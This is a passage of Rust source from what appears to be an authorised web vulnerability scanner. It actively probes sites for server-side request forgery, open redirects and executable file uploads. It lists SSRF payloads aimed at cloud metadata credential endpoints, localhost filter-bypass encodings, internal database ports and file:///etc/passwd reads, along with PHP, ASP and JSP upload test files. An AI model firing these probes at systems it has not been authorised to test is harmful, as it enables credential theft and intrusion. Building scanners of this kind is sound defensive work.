        // Ã¢â€â‚¬Ã¢â€â‚¬ AWS DNS bypass (blocks 169.254.x.x but not DNS) Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        (
            "http://169.254.169.254.nip.io/latest/meta-data/",
            "AWS IMDSv1 via nip.io DNS bypass",
            &["ami-id", "instance-id", "iam/"],
            false,
        ),
        // Ã¢â€â‚¬Ã¢â€â‚¬ GCP metadata Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        (
            "http://metadata.google.internal/computeMetadata/v1/",
            "GCP metadata (v1)",
            &["computeMetadata", "project", "instance"],
            true,
        ),
        (
            "http://169.254.169.254/computeMetadata/v1/",
            "GCP metadata via link-local IP",
            &["computeMetadata", "project"],
            true,
        ),
        (
            "http://metadata.google.internal/",
            "GCP metadata root",
            &["computeMetadata"],
            true,
        ),
        // Ã¢â€â‚¬Ã¢â€â‚¬ Azure IMDS Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        (
            "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
            "Azure IMDS",
            &[
                "azEnvironment",
                "location",
                "vmId",
                "subscriptionId",
                "resourceId",
            ],
            true,
        ),
        // Ã¢â€â‚¬Ã¢â€â‚¬ DigitalOcean Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        (
            "http://169.254.169.254/metadata/v1.json",
            "DigitalOcean metadata",
            &["droplet_id", "hostname", "public_keys", "region"],
            true,
        ),
        // Ã¢â€â‚¬Ã¢â€â‚¬ Alibaba Cloud Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        (
            "http://100.100.100.200/latest/meta-data/",
            "Alibaba Cloud metadata",
            &["instance-id", "eipv4", "region-id"],
            false,
        ),
        // Ã¢â€â‚¬Ã¢â€â‚¬ OpenStack Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        (
            "http://169.254.169.254/openstack/",
            "OpenStack metadata",
            &["content_id", "uuid", "availability_zone"],
            false,
        ),
        // Ã¢â€â‚¬Ã¢â€â‚¬ Localhost Ã¢â‚¬â€ standard Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        (
            "http://127.0.0.1/",
            "localhost (127.0.0.1)",
            &["apache", "nginx", "iis", "tomcat", "x-powered-by"],
            false,
        ),
        (
            "http://localhost/",
            "localhost (hostname)",
            &["apache", "nginx", "iis", "tomcat"],
            false,
        ),
        // Ã¢â€â‚¬Ã¢â€â‚¬ Localhost Ã¢â‚¬â€ IP representation bypasses Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        // Bypass WAFs/filters that only block "127.0.0.1" or "localhost"
        (
            "http://127.1/",
            "localhost short-form (127.1)",
            &["apache", "nginx", "iis"],
            false,
        ),
        (
            "http://127.0.1/",
            "localhost variant (127.0.1)",
            &["apache", "nginx", "iis"],
            false,
        ),
        (
            "http://0/",
            "localhost 0",
            &["apache", "nginx", "iis"],
            false,
        ),
        (
            "http://0.0.0.0/",
            "all-interfaces (0.0.0.0)",
            &["apache", "nginx", "iis"],
            false,
        ),
        (
            "http://2130706433/",
            "localhost decimal (2130706433)",
            &["apache", "nginx", "iis"],
            false,
        ),
        (
            "http://0x7f000001/",
            "localhost hex (0x7f000001)",
            &["apache", "nginx", "iis"],
            false,
        ),
        (
            "http://0177.0.0.1/",
            "localhost octal (0177.0.0.1)",
            &["apache", "nginx", "iis"],
            false,
        ),
        (
            "http://[::1]/",
            "localhost IPv6 ([::1])",
            &["apache", "nginx", "iis"],
            false,
        ),
        (
            "http://[0:0:0:0:0:0:0:1]/",
            "localhost full IPv6",
            &["apache", "nginx", "iis"],
            false,
        ),
        // URL encoding of @-bypass (some parsers treat before @ as credentials)
        (
            "http://127.0.0.1@evil.com/",
            "localhost @-bypass",
            &["apache", "nginx", "iis"],
            false,
        ),
        // Ã¢â€â‚¬Ã¢â€â‚¬ Internal services Ã¢â‚¬â€ specific signatures Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        (
            "http://127.0.0.1:8080/",
            "localhost:8080",
            &["apache", "nginx", "tomcat", "jetty", "x-powered-by: spring"],
            false,
        ),
        (
            "http://127.0.0.1:8443/",
            "localhost:8443",
            &["apache", "nginx", "ssl_error", "certificate"],
            false,
        ),
        (
            "http://127.0.0.1:3000/",
            "localhost:3000 (Node/Rails/dev)",
            &["\"ok\"", "\"status\"", "rails", "express", "sinatra"],
            false,
        ),
        (
            "http://127.0.0.1:8000/",
            "localhost:8000 (Django/Flask)",
            &["django", "flask", "werkzeug", "x-powered-by"],
            false,
        ),
        (
            "http://127.0.0.1:9200/",
            "Elasticsearch (9200)",
            &["cluster_name", "elasticsearch", "\"name\"", "version"],
            false,
        ),
        (
            "http://127.0.0.1:9200/_cat/indices",
            "Elasticsearch index list",
            &["green", "yellow", "red", "index", "docs.count"],
            false,
        ),
        (
            "http://127.0.0.1:6379/",
            "Redis (6379)",
            &["-ERR", "+PONG", "redis_version", "WRONGTYPE"],
            true,
        ),
        (
            "http://127.0.0.1:27017/",
            "MongoDB (27017)",
            &["MongoDB", "ismaster", "you need to enable it"],
            true,
        ),
        (
            "http://127.0.0.1:5432/",
            "PostgreSQL (5432)",
            &["PostgreSQL", "pg_hba.conf", "FATAL"],
            true,
        ),
        (
            "http://127.0.0.1:11211/",
            "Memcached (11211)",
            &["VERSION", "STAT pid", "END\r\n"],
            true,
        ),
        (
            "http://127.0.0.1:4444/",
            "common debug port (4444)",
            &["<html", "{\"", "connected"],
            false,
        ),
        // Ã¢â€â‚¬Ã¢â€â‚¬ Protocol bypasses Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        // file:// Ã¢â‚¬â€ server fetches local file, response leaks content
        (
            "file:///etc/passwd",
            "file-scheme /etc/passwd",
            &["root:x:0:0:", "/bin/bash", "nobody:x:"],
            false,
        ),
        (
            "file:///etc/hosts",
            "file-scheme /etc/hosts",
            &["127.0.0.1", "localhost"],
            false,
        ),
        (
            "file:///windows/win.ini",
            "file-scheme win.ini",
            &["[fonts]", "[extensions]", "for 16-bit"],
            false,
        ),
        (
            "file://localhost/etc/passwd",
            "file-scheme with localhost",
            &["root:x:0:0:", "/bin/bash"],
            false,
        ),
        // Ã¢â€â‚¬Ã¢â€â‚¬ Internal network ranges Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        (
            "http://192.168.1.1/",
            "gateway 192.168.1.1",
            &["router", "gateway", "admin", "login", "firmware"],
            false,
        ),
        (
            "http://192.168.0.1/",
            "gateway 192.168.0.1",
            &["router", "gateway", "admin", "login", "firmware"],
            false,
        ),
        (
            "http://10.0.0.1/",
            "internal 10.0.0.1",
            &["router", "gateway", "admin", "login"],
            false,
        ),
    ];

    let mut cases: Vec<ProbeCase> = Vec::new();

    for url in crawled_urls {
        let pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();
        for (k, v) in &pairs {
            let k_lower = k.to_lowercase();
            if ssrf_param_names.iter().any(|p| k_lower.contains(p))
                || v.starts_with("http://")
                || v.starts_with("https://")
                || v.starts_with("ftp://")
            {
                cases.push((url.clone(), pairs.clone(), k.clone()));
            }
        }
    }

    append_common_param_cases(&mut cases, base_url, crawled_urls, &ssrf_param_names, 4, 4);

    // Cap cases to avoid long scan times Ã¢â‚¬â€ prefer crawled URL params (they're real)
    cases.truncate(8);

    'outer: for (url, orig_pairs, probe_key) in &cases {
        for (inject_url, probe_name, sigs, case_sensitive) in probes {
            let probe_url = build_probe_url(url, orig_pairs, probe_key, inject_url);
            let Ok(resp) = client.get(probe_url.clone()).send().await else {
                continue;
            };
            let status = resp.status().as_u16();
            // Accept 200, 403, 500 Ã¢â‚¬â€ server may return error but still leak content
            if status == 404 || status == 400 {
                continue;
            }
            let Ok(bytes) = resp.bytes().await else {
                continue;
            };
            let cap = bytes.len().min(max_body_bytes);
            let raw = String::from_utf8_lossy(&bytes[..cap]);
            let body_cmp: std::borrow::Cow<str> = if *case_sensitive {
                std::borrow::Cow::Borrowed(&raw)
            } else {
                std::borrow::Cow::Owned(raw.to_lowercase())
            };

            if let Some(match_info) = ssrf_signature_match(&body_cmp, sigs, *case_sensitive) {
                let first_sig = match_info
                    .split(',')
                    .next()
                    .map(str::trim)
                    .unwrap_or_default();
                let first_sig_cmp = if *case_sensitive {
                    first_sig.to_string()
                } else {
                    first_sig.to_lowercase()
                };
                let idx = body_cmp.find(first_sig_cmp.as_str()).unwrap_or(0);
                let start = idx.saturating_sub(30);
                let end = (idx + 120).min(raw.len());
                findings.push(finding(
                    rule, &probe_url, Some(probe_key.clone()), "active probe",
                    format!(
                        "SSRF confirmed: '{probe_key}' accepted '{inject_url}' ({probe_name}), response contains metadata/service signatures [{match_info}]: ...{}...",
                        sample(&raw[start..end], 200)
                    ),
                ));
                break 'outer;
            }
        }
    }

    findings
}

fn ssrf_signature_match(body: &str, signatures: &[&str], case_sensitive: bool) -> Option<String> {
    let matches = signatures
        .iter()
        .filter(|sig| {
            let needle = if case_sensitive {
                (*sig).to_string()
            } else {
                sig.to_lowercase()
            };
            body.contains(needle.as_str())
        })
        .copied()
        .collect::<Vec<_>>();

    if matches.len() >= 2 {
        return Some(matches.join(", "));
    }

    let only = matches.first().copied()?;
    if is_strong_ssrf_signature(only) {
        Some(only.to_string())
    } else {
        None
    }
}

fn is_strong_ssrf_signature(signature: &str) -> bool {
    matches!(
        signature,
        "AccessKeyId"
            | "SecretAccessKey"
            | "security-credentials"
            | "computeMetadata"
            | "azEnvironment"
            | "vmId"
            | "subscriptionId"
            | "resourceId"
            | "droplet_id"
            | "public_keys"
            | "content_id"
            | "uuid"
            | "root:x:0:0:"
            | "/bin/bash"
            | "[fonts]"
            | "-ERR"
            | "+PONG"
            | "redis_version"
            | "MongoDB"
            | "PostgreSQL"
            | "pg_hba.conf"
            | "FATAL"
    )
}

pub(super) async fn check_open_redirect(
    _client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
) -> Option<ScanFinding> {
    let probe_target = "https://evil.rulescan-probe.invalid/";
    let default_params = vec![
        "next",
        "url",
        "redirect",
        "return",
        "returnTo",
        "goto",
        "dest",
        "destination",
        "redirect_uri",
        "callback",
        "rurl",
        "target",
        "to",
        "link",
        "forward",
        "path",
        "continue",
        "success_url",
        "return_url",
        "redirect_url",
        "back",
    ];
    let redirect_params: Vec<&str> = rule
        .params
        .get("params")
        .and_then(|v| v.as_array())
        .map(|arr| arr.iter().filter_map(|v| v.as_str()).collect())
        .unwrap_or(default_params);

    let no_follow = reqwest::Client::builder()
        .redirect(Policy::none())
        .timeout(Duration::from_secs(10))
        .user_agent("RuleScan/0.1 authorized-security-assessment")
        .build()
        .ok()?;

    // Probe params already found on crawled pages (most likely to be real redirects)
    for url in crawled_urls {
        let orig_pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();
        for (probe_key, _) in &orig_pairs {
            if !redirect_params
                .iter()
                .any(|p| p.eq_ignore_ascii_case(probe_key))
            {
                continue;
            }
            let mut probe_url = url.clone();
            {
                let mut qp = probe_url.query_pairs_mut();
                qp.clear();
                for (k, v) in &orig_pairs {
                    qp.append_pair(k, if k == probe_key { probe_target } else { v });
                }
            }
            let Ok(resp) = no_follow.get(probe_url).send().await else {
                continue;
            };
            let status = resp.status().as_u16();
            if (301..=308).contains(&status) {
                if let Some(loc) = header_value(resp.headers(), "location") {
                    if loc.contains("evil.rulescan-probe.invalid") {
                        return Some(finding(
                            rule,
                            url,
                            Some(probe_key.clone()),
                            "active probe",
                            format!("Parameter '{probe_key}' on {url} redirected to: {loc}"),
                        ));
                    }
                }
            }
        }
    }

    // Fallback: inject redirect params into base URL
    for param in &redirect_params {
        let mut probe_url = base_url.clone();
        probe_url.query_pairs_mut().append_pair(param, probe_target);
        let Ok(response) = no_follow.get(probe_url).send().await else {
            continue;
        };
        let status = response.status().as_u16();
        if (301..=308).contains(&status) {
            if let Some(location) = header_value(response.headers(), "location") {
                if location.contains("evil.rulescan-probe.invalid") {
                    return Some(finding(
                        rule,
                        base_url,
                        Some((*param).to_string()),
                        "active probe",
                        format!(
                            "Parameter '{param}' reflected external domain in Location: {location}"
                        ),
                    ));
                }
            }
        }
    }

    None
}

pub(super) async fn check_file_upload(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    form_actions: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let dangerous_exts: &[(&str, &str, &str)] = &[
        (
            "test.php",
            "<?php echo 'rs_upload_test_'.phpversion(); ?>",
            "php",
        ),
        (
            "test.php5",
            "<?php echo 'rs_upload_test_'.phpversion(); ?>",
            "php5",
        ),
        ("test.phtml", "<?php echo 'rs_upload_test_'; ?>", "phtml"),
        (
            "test.asp",
            "<% Response.Write(\"rs_upload_test_\") %>",
            "asp",
        ),
        ("test.jsp", "<%= \"rs_upload_test_\" %>", "jsp"),
        ("test.shtml", "<!--#echo var=\"DOCUMENT_ROOT\"-->", "shtml"),
    ];
    let execution_marker = "rs_upload_test_";

    let known_upload_paths = [
        "/upload",
        "/api/upload",
        "/file/upload",
        "/files/upload",
        "/image/upload",
        "/api/files",
        "/media/upload",
        "/attachments",
    ];
    let mut upload_endpoints: Vec<Url> = Vec::new();
    for url in form_actions {
        let p = url.path().to_lowercase();
        if p.contains("upload") || p.contains("file") || p.contains("media") {
            upload_endpoints.push(url.clone());
        }
    }
    for url in crawled_urls {
        let p = url.path().to_lowercase();
        if p.contains("upload") || p.contains("file") || p.contains("media") {
            upload_endpoints.push(url.clone());
        }
    }
    for path in &known_upload_paths {
        let mut url = base_url.clone();
        url.set_path(path);
        upload_endpoints.push(url);
    }
    upload_endpoints.dedup_by(|a, b| a.path() == b.path());
    upload_endpoints.truncate(8);

    for endpoint in &upload_endpoints {
        for (filename, content, ext) in dangerous_exts {
            let part = reqwest::multipart::Part::bytes(content.as_bytes().to_vec())
                .file_name(*filename)
                .mime_str("application/octet-stream")
                .unwrap_or_else(|_| reqwest::multipart::Part::bytes(content.as_bytes().to_vec()));
            let form = reqwest::multipart::Form::new().part("file", part);

            let Ok(resp) = client.post(endpoint.as_str()).multipart(form).send().await else {
                continue;
            };

            let status = resp.status().as_u16();
            let headers = resp.headers().clone();
            let body = resp.text().await.unwrap_or_default();
            let cap = body.len().min(max_body_bytes);
            let body_str = &body[..cap];

            if status == 200 || status == 201 {
                if body_str.contains(execution_marker) {
                    findings.push(ScanFinding {
                        id: rule.id.clone(),
                        title: rule.title.clone(),
                        severity: "critical".to_string(),
                        confidence: "high".to_string(),
                        url: endpoint.to_string(),
                        parameter: Some(format!("file={filename}")),
                        location: endpoint.path().to_string(),
                        evidence: format!(
                            "CRITICAL: Uploaded {ext} file executed by server Ã¢â‚¬â€ RCE likely. Marker '{execution_marker}' returned in response."
                        ),
                        remediation: rule.remediation.clone(),
                        references: rule.references.clone(),
                        evidence_request: Some(format!(
                            "POST {}\nContent-Type: multipart/form-data\n\nfile={filename}\n{}",
                            endpoint,
                            sample(content, 500)
                        )),
                        evidence_response: Some(format_probe_response(status, &headers, body_str, 2000)),
                    });
                    return findings;
                }
                let url_sigs = ["/upload", "/files/", "/media/", "/static/", ext];
                for sig in &url_sigs {
                    if body_str.contains(sig) {
                        findings.push(ScanFinding {
                            id: rule.id.clone(),
                            title: rule.title.clone(),
                            severity: rule.severity.clone(),
                            confidence: "medium".to_string(),
                            url: endpoint.to_string(),
                            parameter: Some(format!("file={filename}")),
                            location: endpoint.path().to_string(),
                            evidence: format!(
                                "Upload endpoint accepted {ext} file '{filename}' (HTTP {status}). Response suggests file was stored: {}",
                                sample(body_str, 120)
                            ),
                            remediation: rule.remediation.clone(),
                            references: rule.references.clone(),
                            evidence_request: Some(format!(
                                "POST {}\nContent-Type: multipart/form-data\n\nfile={filename}\n{}",
                                endpoint,
                                sample(content, 500)
                            )),
                            evidence_response: Some(format_probe_response(status, &headers, body_str, 2000)),
                        });
                        return findings;
                    }
                }
            }
        }
    }

    findings
}
